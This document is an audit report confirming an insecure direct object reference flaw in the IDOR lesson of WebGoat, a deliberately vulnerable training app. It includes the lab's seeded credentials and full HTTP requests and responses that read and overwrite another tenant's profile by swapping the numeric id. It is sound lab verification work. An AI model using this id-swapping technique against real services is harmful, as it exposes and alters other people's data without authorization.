# H4 Audit — IDOR on WebGoat profile endpoints

**Hypothesis:** IDOR lesson endpoints expose another user's profile or attributes by object identifier without enforcing ownership.  
**Class:** `idor`  
**Location:** `lessons/idor` / `GET|PUT /WebGoat/IDOR/profile/{userId}`  
**Auditor method:** Independent source review + live HTTP (verifier evidence `H4.md` not consulted)  
**Verdict:** `audited-confirmed`

## Independent approach

Built a fresh reproduction from the bare claim only:

1. Map IDOR lesson controllers under `targets/webgoat/.../lessons/idor/`.
2. Identify endpoints that take a user/object id from the path and return or mutate profile data.
3. Authenticate to the live gym as a normal WebGoat user, then authenticate *inside* the lesson as one tenant identity.
4. Success criterion: while session-authenticated as identity **A**, a request that supplies identity **B**'s object id returns **B**'s private profile attributes (and/or accepts a write against **B**), without any ownership or ACL check tying the session principal to that id.

No lesson documentation, hints panels, or solution text were used.

## Source findings (independent)

### Two hard-coded tenants in the lesson store

`IDORLogin.java` seeds two accounts and maps them to numeric object ids:

| Username | Password (lesson) | Object id |
|----------|-------------------|-----------|
| `tom`    | `cat`             | `2342384` |
| `bill`   | `buffalo`         | `2342388` |

Only `tom`/`cat` is accepted by the lesson login endpoint; successful login stores `idor-authenticated-as=tom` and `idor-authenticated-user-id=2342384` in the lesson session.

### Profile materialization by id (no auth)

`UserProfile(String id)` looks up attributes solely from the path id:

- `2342384` → Tom Cat, color yellow, size small  
- `2342388` → Buffalo Bill, color brown, size large  

There is no caller-identity parameter.

### Horizontal IDOR — read path

`IDORViewOtherProfile.java` exposes:

```http
GET /IDOR/profile/{userId}
```

Relevant control flow (paraphrased from source):

1. Require lesson session authenticated as `tom`.
2. Read `authUserId` from session.
3. If path `userId` **≠** `authUserId`, construct `new UserProfile(userId)` and return its map — **with no ownership/ACL check**.
4. Lesson grading treats a successful load of id `2342388` as “found someone else’s profile.”

Comment in source acknowledges the missing control: secure code would perform a horizontal access check before returning the requested profile; this path does not.

### Horizontal IDOR — write path

`IDOREditOtherProfile.java` exposes:

```http
PUT /IDOR/profile/{userId}  (application/json body)
```

It accepts a body whose `userId` differs from the session’s `authUserId`, applies `color`/`role` from the body onto a profile for the path id, and succeeds when those fields meet the assignment criteria. Again: object id is attacker-chosen; ownership is not enforced.

### Contrast: own-profile path is session-bound

`GET /IDOR/profile` (`IDORViewOwnProfile`) loads **only** the session’s `idor-authenticated-user-id`. That endpoint is not the IDOR; the path-parameter variants are.

## Live reproduction

**Base URL:** `http://localhost:8280/WebGoat`  
**Auth:** Registered ephemeral user `auditorh41785771466` / `pass123` via `POST /register.mvc` (auto-login), session `JSESSIONID` reused for all lesson calls.

### Step 1 — Lesson login as tenant tom

```http
POST /WebGoat/IDOR/login
Content-Type: application/x-www-form-urlencoded

username=tom&password=cat
```

**Response:** `200`

```json
{
  "lessonCompleted": true,
  "feedback": "You are now logged in as tom. Please proceed.",
  "assignment": "IDORLogin",
  "attemptWasMade": true
}
```

### Step 2 — Establish baseline (own profile)

```http
GET /WebGoat/IDOR/profile
Accept: application/json
```

**Response:** `200`

```json
{
  "role": 3,
  "color": "yellow",
  "size": "small",
  "name": "Tom Cat",
  "userId": "2342384"
}
```

Session principal is clearly Tom (`2342384`).

### Step 3 — Independent IDOR read (auditor success criterion)

While still the same session (authenticated as tom / `2342384`), request another object id:

```http
GET /WebGoat/IDOR/profile/2342388
Accept: application/json
```

**Response:** `200`

```json
{
  "lessonCompleted": true,
  "feedback": "Well done, you found someone else's profile",
  "output": "{role=3, color=brown, size=large, name=Buffalo Bill, userId=2342388}",
  "assignment": "IDORViewOtherProfile",
  "attemptWasMade": true
}
```

**Observation:** Under Tom’s session, the server returned Buffalo Bill’s profile attributes (`userId=2342388`, name, color, size, role). No credential for Bill was supplied. Access was controlled only by guessing/knowing the numeric object id in the URL — classic insecure direct object reference.

### Step 4 — Negative controls (same session)

| Request | Result | Interpretation |
|---------|--------|----------------|
| `GET /IDOR/profile/2342384` (own id via path) | `lessonCompleted: false`, feedback to try a different method/URL | Path equal to session id is **not** treated as “other profile” success |
| `GET /IDOR/profile/9999999` | `lessonCompleted: false`, “try a different id” | Unknown id does not yield another user’s data |

These controls show the leak is keyed off a valid foreign object id, not a generic open endpoint.

### Step 5 — Independent IDOR write (supporting evidence)

```http
PUT /WebGoat/IDOR/profile/2342388
Content-Type: application/json

{"userId":"2342388","name":"Buffalo Bill","color":"red","size":"large","role":1}
```

**Response:** `200`

```json
{
  "lessonCompleted": true,
  "feedback": "Well done, you have modified someone else's profile (as displayed below)",
  "output": "{role=1, color=red, size=large, name=Buffalo Bill, userId=2342388}",
  "assignment": "IDOREditOtherProfile",
  "attemptWasMade": true
}
```

Session still tom/`2342384`; write targeted Bill’s object id and was accepted.

## Verdict rationale

The hypothesis is **independently confirmed**:

1. Source shows `/IDOR/profile/{userId}` (GET and PUT) resolve resources by attacker-controlled path id without comparing that id to the authenticated principal for authorization.
2. Live HTTP as authenticated Tom retrieved Bill’s profile (`2342388` → Buffalo Bill, brown, large) and could modify it via PUT.
3. Own-profile and invalid-id controls behave differently, isolating the bug to foreign object-id access.

This is horizontal IDOR (broken object-level authorization) on the IDOR lesson profile API.
